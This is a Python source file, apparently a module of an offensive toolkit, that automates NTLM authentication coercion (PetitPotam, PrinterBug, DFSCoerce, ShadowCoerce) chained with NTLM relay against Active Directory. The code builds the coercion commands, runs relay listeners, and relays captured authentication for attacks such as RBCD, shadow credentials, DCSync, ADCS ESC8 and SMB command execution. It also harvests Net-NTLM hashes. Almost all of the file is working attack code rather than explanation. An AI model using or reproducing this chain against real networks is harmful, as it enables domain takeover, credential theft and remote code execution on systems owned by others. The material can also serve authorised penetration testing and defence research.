"""
winxploit.modules.ad.relay.coerce_and_relay - Coercion + Relay Orchestrator
=============================================================================

Single-command module that chains authentication coercion with NTLM relay
in one automated flow:

1. Starts the relay server (SMB + HTTP listeners).
2. Triggers coercion against the target (PetitPotam, PrinterBug, etc.).
3. Waits for the coerced authentication to arrive at the relay server.
4. Relays the authentication to the target service.
5. Reports the combined results.

This removes the need to manually coordinate two separate modules and
ensures the relay server is ready before coercion is triggered.

**OPSEC Considerations**:

- Combines the OPSEC impact of both coercion and relay.
- The relay server binds to privileged ports.
- Coercion generates RPC traffic to the coercion target.
- Relay generates LDAP/HTTP/SMB traffic to the relay target.

MITRE ATT&CK:
    - T1187 (Forced Authentication)
    - T1557.001 (LLMNR/NBT-NS Poisoning and SMB Relay)
    - T1550.002 (Use Alternate Authentication Material: Pass the Hash)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Conditional imports
# ---------------------------------------------------------------------------

try:
    from winxploit.relay.server import RelayServer, RelayConfig, RelayAttack

    _HAS_RELAY = True
except ImportError:
    _HAS_RELAY = False

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_COERCION_METHODS = ["petitpotam", "printerbug", "dfscoerce", "shadowcoerce"]

_ATTACK_MAP: dict[str, str] = {
    "rbcd": "ldap_rbcd",
    "shadow_cred": "ldap_shadow_cred",
    "dcsync": "ldap_dcsync",
    "adcs_esc8": "adcs_esc8",
    "smb_exec": "smb_exec",
    "add_computer": "ldap_add_computer",
    "capture_only": "capture_only",
}


# ---------------------------------------------------------------------------
# CoerceAndRelayModule
# ---------------------------------------------------------------------------


class CoerceAndRelayModule(BaseModule):
    """Orchestrates coercion + relay in a single automated flow.

    Typical usage::

        use ad/coerce_and_relay
        set COERCION_TARGET dc01.corp.local
        set RELAY_TARGET ldap://dc01.corp.local
        set ATTACK rbcd
        set LISTENER 10.0.0.50
        set COERCION_METHOD petitpotam
        set MACHINE_ACCOUNT FAKE01$
        set MACHINE_PASSWORD Passw0rd!
        run

    The module automatically:
    1. Starts the relay server on the LISTENER address.
    2. Executes the chosen coercion method against COERCION_TARGET.
    3. Waits for the coerced auth to be relayed to RELAY_TARGET.
    4. Reports results including captured hashes and relay output.
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/coerce_and_relay"
    description = (
        "Automated coercion + relay -- trigger authentication coercion "
        "and relay to LDAP/HTTP/SMB in a single command"
    )
    authors = [
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1187/",
        "https://attack.mitre.org/techniques/T1557/001/",
        "https://www.thehacker.recipes/a-d/movement/ntlm/relay",
    ]
    mitre_attack = ["T1187", "T1557.001", "T1550.002"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "RPC coercion traffic to coercion target (port 445)",
        "SMB/HTTP relay listener on attacker host",
        "NTLM authentication from victim to attacker relay server",
        "LDAP/HTTP/SMB traffic from relay server to relay target",
        "AD object modifications (RBCD, shadow creds, computer accounts)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    def __init__(self) -> None:
        super().__init__()
        self._relay_server: RelayServer | None = None

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="COERCION_METHOD",
            description="Coercion technique to use",
            option_type=OptionType.ENUM,
            required=True,
            default="petitpotam",
            choices=_COERCION_METHODS,
        )
        self.register_option(
            name="COERCION_TARGET",
            description="Target host to coerce (the machine that will authenticate)",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="RELAY_TARGET",
            description="Relay target URI (e.g. ldap://dc01, https://adcs01)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="ATTACK",
            description="Relay attack type",
            option_type=OptionType.ENUM,
            required=True,
            default="rbcd",
            choices=list(_ATTACK_MAP.keys()),
        )
        self.register_option(
            name="LISTENER",
            description="Attacker IP address for relay server listener",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="SMB_PORT",
            description="SMB relay listener port",
            option_type=OptionType.PORT,
            required=True,
            default=445,
        )
        self.register_option(
            name="HTTP_PORT",
            description="HTTP relay listener port",
            option_type=OptionType.PORT,
            required=True,
            default=80,
        )
        self.register_option(
            name="DOMAIN",
            description="Target domain (for authenticated coercion)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username (for authenticated coercion)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="PASSWORD",
            description="Domain password (for authenticated coercion)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash coercion",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="MACHINE_ACCOUNT",
            description="Machine account name (for RBCD / add-computer)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="MACHINE_PASSWORD",
            description="Machine account password",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TEMPLATE",
            description="ADCS certificate template (for adcs_esc8)",
            option_type=OptionType.STRING,
            required=False,
            default="User",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute (for smb_exec)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TIMEOUT",
            description="Seconds to wait for relay completion",
            option_type=OptionType.INTEGER,
            required=True,
            default=300,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify coercion and relay prerequisites."""
        if not _HAS_RELAY:
            return CheckResult.not_vulnerable(
                details=(
                    "Impacket relay modules are not available.  "
                    "Install with: pip install impacket"
                ),
            )

        coercion_target = self.get_option("COERCION_TARGET")
        relay_target = self.get_option("RELAY_TARGET")
        coercion_method = self.get_option("COERCION_METHOD")
        attack = self.get_option("ATTACK")

        details_parts = [
            f"Coercion: {coercion_method} -> {coercion_target}",
            f"Relay:    {relay_target} (attack={attack})",
        ]

        # Check if coercion target port 445 is reachable
        reachable = await self._check_port(session, coercion_target, 445)
        if reachable:
            details_parts.append(f"Coercion target {coercion_target}:445 is reachable")
        else:
            details_parts.append(
                f"WARNING: Coercion target {coercion_target}:445 not reachable"
            )

        # Check if authenticated coercion credentials are needed
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        if coercion_method != "petitpotam" and (not domain or not username):
            details_parts.append(
                f"WARNING: {coercion_method} requires authentication "
                f"(set DOMAIN and USERNAME)"
            )

        return CheckResult.likely_vulnerable(
            confidence=0.6,
            details="\n".join(details_parts),
        )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the coercion + relay chain."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []

        if not _HAS_RELAY:
            return ModuleResult.failure(
                error="Impacket relay modules are not available",
            )

        # Gather options
        coercion_method = self.get_option("COERCION_METHOD")
        coercion_target = self.get_option("COERCION_TARGET")
        relay_target = self.get_option("RELAY_TARGET")
        attack = self.get_option("ATTACK")
        listener = self.get_option("LISTENER")
        smb_port = self.get_option("SMB_PORT")
        http_port = self.get_option("HTTP_PORT")
        domain = self.get_option("DOMAIN") or ""
        username = self.get_option("USERNAME") or ""
        password = self.get_option("PASSWORD") or ""
        ntlm_hash = self.get_option("NTLM_HASH") or ""
        machine_account = self.get_option("MACHINE_ACCOUNT") or ""
        machine_password = self.get_option("MACHINE_PASSWORD") or ""
        template = self.get_option("TEMPLATE") or "User"
        command = self.get_option("COMMAND") or ""
        timeout = self.get_option("TIMEOUT")

        attack_enum = RelayAttack(_ATTACK_MAP.get(attack, "capture_only"))

        output_lines.append("=" * 72)
        output_lines.append("  Coerce + Relay Orchestrator")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Coercion:    {coercion_method}")
        output_lines.append(f"  Coerce to:   {coercion_target}")
        output_lines.append(f"  Relay to:    {relay_target}")
        output_lines.append(f"  Attack:      {attack}")
        output_lines.append(f"  Listener:    {listener}")
        output_lines.append(f"  Timeout:     {timeout}s")
        if domain and username:
            output_lines.append(f"  Auth:        {domain}\\{username}")
        output_lines.append("")

        try:
            # -------------------------------------------------------
            # Step 1: Start relay server
            # -------------------------------------------------------
            output_lines.append("[*] Step 1: Starting relay server...")

            config = RelayConfig(
                listen_host="0.0.0.0",
                smb_port=smb_port,
                http_port=http_port,
                targets=[relay_target],
                attack_type=attack_enum,
                machine_account=machine_account,
                machine_password=machine_password,
                template=template,
                command=command,
                domain=domain,
                timeout=timeout,
            )

            self._relay_server = RelayServer(config)
            await self._relay_server.start()
            output_lines.append(
                f"[+] Relay server started (SMB:{smb_port}, HTTP:{http_port})"
            )
            output_lines.append("")

            # -------------------------------------------------------
            # Step 2: Trigger coercion
            # -------------------------------------------------------
            output_lines.append("[*] Step 2: Triggering coercion...")
            output_lines.append(
                f"[*] Method: {coercion_method} -> {coercion_target}"
            )

            coercion_result = await self._execute_coercion(
                session, coercion_method, coercion_target, listener,
                http_port, domain, username, password, ntlm_hash,
            )

            if coercion_result["success"]:
                output_lines.append(
                    f"[+] Coercion triggered successfully via {coercion_method}"
                )
            else:
                output_lines.append(
                    f"[-] Coercion attempt via {coercion_method}: "
                    f"{coercion_result.get('error', 'unknown error')}"
                )
                output_lines.append(
                    "[*] Continuing to wait for relay in case coercion "
                    "was partially successful..."
                )
            output_lines.append("")

            # -------------------------------------------------------
            # Step 3: Wait for relay
            # -------------------------------------------------------
            output_lines.append(
                f"[*] Step 3: Waiting for relay (timeout={timeout}s)..."
            )

            relay_result = await self._relay_server.wait_for_relay(
                timeout=timeout,
            )

            if relay_result is not None:
                output_lines.append("")
                output_lines.append("[+] RELAY SUCCESSFUL!")
                output_lines.append(
                    f"    User:    {relay_result.domain}\\{relay_result.username}"
                )
                output_lines.append(f"    From:    {relay_result.client_ip}")
                output_lines.append(f"    Target:  {relay_result.target}")

                if relay_result.relayed and relay_result.relay_result:
                    output_lines.append("")
                    output_lines.append("[+] Attack results:")
                    for key, value in relay_result.relay_result.items():
                        if key != "timestamp":
                            output_lines.append(f"    {key}: {value}")
            else:
                output_lines.append(
                    f"[-] No relay completed within {timeout}s"
                )

            # -------------------------------------------------------
            # Report results
            # -------------------------------------------------------
            captured = self._relay_server.captured_auths
            relayed = self._relay_server.relayed_auths
            hash_summary = self._relay_server.hash_capture.summary()

            if captured:
                output_lines.append("")
                output_lines.append(
                    f"[*] Captured {len(captured)} authentication(s):"
                )
                for auth in captured:
                    output_lines.append(
                        f"    {auth.domain}\\{auth.username} from {auth.client_ip}"
                    )

            if hash_summary["total"] > 0:
                output_lines.append("")
                output_lines.append(
                    f"[*] Net-NTLM hashes: {hash_summary['total']} "
                    f"(v1={hash_summary['ntlmv1']}, v2={hash_summary['ntlmv2']})"
                )

            # Summary
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  COERCE + RELAY RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Coercion:       {coercion_method} -> {'OK' if coercion_result['success'] else 'FAILED'}")
            output_lines.append(f"  Captured auths: {len(captured)}")
            output_lines.append(f"  Relayed auths:  {len(relayed)}")
            output_lines.append(f"  Hashes:         {hash_summary['total']}")
            output_lines.append("=" * 72)

            # Build credentials
            creds_found: list[CredentialInfo] = []
            for h_data in self._relay_server.hash_capture.to_credential_infos():
                creds_found.append(CredentialInfo(
                    cred_type=h_data["cred_type"],
                    domain=h_data["domain"],
                    username=h_data["username"],
                    value=h_data["value"],
                    source=h_data["source"],
                ))

            # Stop the relay server
            await self._relay_server.stop()

            overall_success = len(relayed) > 0 or len(captured) > 0

            if not overall_success:
                return ModuleResult.failure(
                    error="No authentication captured or relayed",
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            logger.error("Coerce and relay failed: %s", exc)
            # Attempt to stop relay server on error
            if self._relay_server is not None and self._relay_server.is_running:
                try:
                    await self._relay_server.stop()
                except Exception:
                    pass
            return ModuleResult.failure(
                error=f"Coerce and relay failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "coercion_method": coercion_method,
                "coercion_target": coercion_target,
                "coercion_success": coercion_result["success"],
                "relay_target": relay_target,
                "attack_type": attack,
                "captured_count": len(captured),
                "relayed_count": len(relayed),
                "hash_count": hash_summary["total"],
                "captured_auths": [a.to_dict() for a in captured],
                "relayed_auths": [a.to_dict() for a in relayed],
                "hash_summary": hash_summary,
            },
            credentials_found=creds_found,
            mitre_techniques_used=["T1187", "T1557.001", "T1550.002"],
            next_recommended=[
                "ad/delegation",
                "ad/shadow_credentials",
                "ad/acl_abuse",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Stop the relay server if still running."""
        if self._relay_server is not None and self._relay_server.is_running:
            try:
                await self._relay_server.stop()
                logger.info("Relay server stopped during cleanup")
                return True
            except Exception as exc:
                logger.error("Failed to stop relay server: %s", exc)
                return False
        return True

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _execute_coercion(
        self,
        session: Any,
        method: str,
        target: str,
        listener: str,
        listener_port: int,
        domain: str,
        username: str,
        password: str,
        ntlm_hash: str,
    ) -> dict[str, Any]:
        """Execute authentication coercion against the target.

        Args:
            session:        Active session for command execution.
            method:         Coercion technique name.
            target:         Host to coerce.
            listener:       Attacker IP (relay server).
            listener_port:  Listener port for the coercion callback.
            domain:         Domain for authenticated coercion.
            username:       Username for authenticated coercion.
            password:       Password for authenticated coercion.
            ntlm_hash:      NTLM hash for PtH coercion.

        Returns:
            Dict with ``success``, ``technique``, ``output``, ``error``.
        """
        safe_target = sanitize_command_arg(target)
        safe_listener = sanitize_command_arg(listener)

        # Build authentication arguments
        auth_parts: list[str] = []
        if domain and username:
            safe_domain = sanitize_command_arg(domain)
            safe_username = sanitize_command_arg(username)
            auth = f"{safe_domain}/{safe_username}"
            if password:
                safe_password = sanitize_command_arg(password)
                auth += f":{safe_password}"
            auth_parts.append(auth)

        # Build coercion command based on method
        if method == "petitpotam":
            cmd_parts = ["petitpotam.py"]
            if ntlm_hash:
                safe_hash = sanitize_command_arg(ntlm_hash)
                cmd_parts.append(f"-hashes {self._normalize_ntlm_hash(safe_hash)}")
            if auth_parts:
                cmd_parts.append(auth_parts[0])
            else:
                cmd_parts.append("''")
            cmd_parts.extend([safe_listener, safe_target])

        elif method == "printerbug":
            if not auth_parts:
                return {
                    "success": False,
                    "technique": method,
                    "error": "PrinterBug requires authentication",
                }
            cmd_parts = ["printerbug.py", auth_parts[0], safe_target, safe_listener]
            if ntlm_hash:
                safe_hash = sanitize_command_arg(ntlm_hash)
                cmd_parts.append(f"-hashes {self._normalize_ntlm_hash(safe_hash)}")

        elif method == "dfscoerce":
            if not domain or not username:
                return {
                    "success": False,
                    "technique": method,
                    "error": "DFSCoerce requires authentication",
                }
            safe_domain = sanitize_command_arg(domain)
            safe_username = sanitize_command_arg(username)
            cmd_parts = [
                "dfscoerce.py",
                "-d", safe_domain,
                "-u", safe_username,
            ]
            if password:
                cmd_parts.extend(["-p", sanitize_command_arg(password)])
            if ntlm_hash:
                safe_hash = sanitize_command_arg(ntlm_hash)
                cmd_parts.extend(["-hashes", self._normalize_ntlm_hash(safe_hash)])
            cmd_parts.extend([safe_listener, safe_target])

        elif method == "shadowcoerce":
            if not domain or not username:
                return {
                    "success": False,
                    "technique": method,
                    "error": "ShadowCoerce requires authentication",
                }
            safe_domain = sanitize_command_arg(domain)
            safe_username = sanitize_command_arg(username)
            cmd_parts = [
                "shadowcoerce.py",
                "-d", safe_domain,
                "-u", safe_username,
            ]
            if password:
                cmd_parts.extend(["-p", sanitize_command_arg(password)])
            if ntlm_hash:
                safe_hash = sanitize_command_arg(ntlm_hash)
                cmd_parts.extend(["-hashes", self._normalize_ntlm_hash(safe_hash)])
            cmd_parts.extend([safe_listener, safe_target])

        else:
            return {
                "success": False,
                "technique": method,
                "error": f"Unknown coercion method: {method}",
            }

        cmd = " ".join(cmd_parts)

        try:
            stdout, stderr, rc = await self._exec(session, cmd)

            success = (
                rc == 0
                or "triggered" in stdout.lower()
                or "success" in stdout.lower()
                or "attack worked" in stdout.lower()
            )

            return {
                "success": success,
                "technique": method,
                "output": stdout,
                "error": stderr if not success else "",
            }

        except Exception as exc:
            return {
                "success": False,
                "technique": method,
                "error": str(exc),
            }

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command via session and return (stdout, stderr, rc)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int,
    ) -> bool:
        """Check if host:port is reachable."""
        try:
            stdout, _, rc = await self._exec(
                session,
                f"bash -c 'echo > /dev/tcp/{sanitize_command_arg(host)}/{int(port)}' 2>/dev/null",
            )
            return rc == 0
        except Exception:
            return False

    @staticmethod
    def _normalize_ntlm_hash(ntlm_hash: str) -> str:
        """Ensure the NTLM hash is in LM:NT format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash
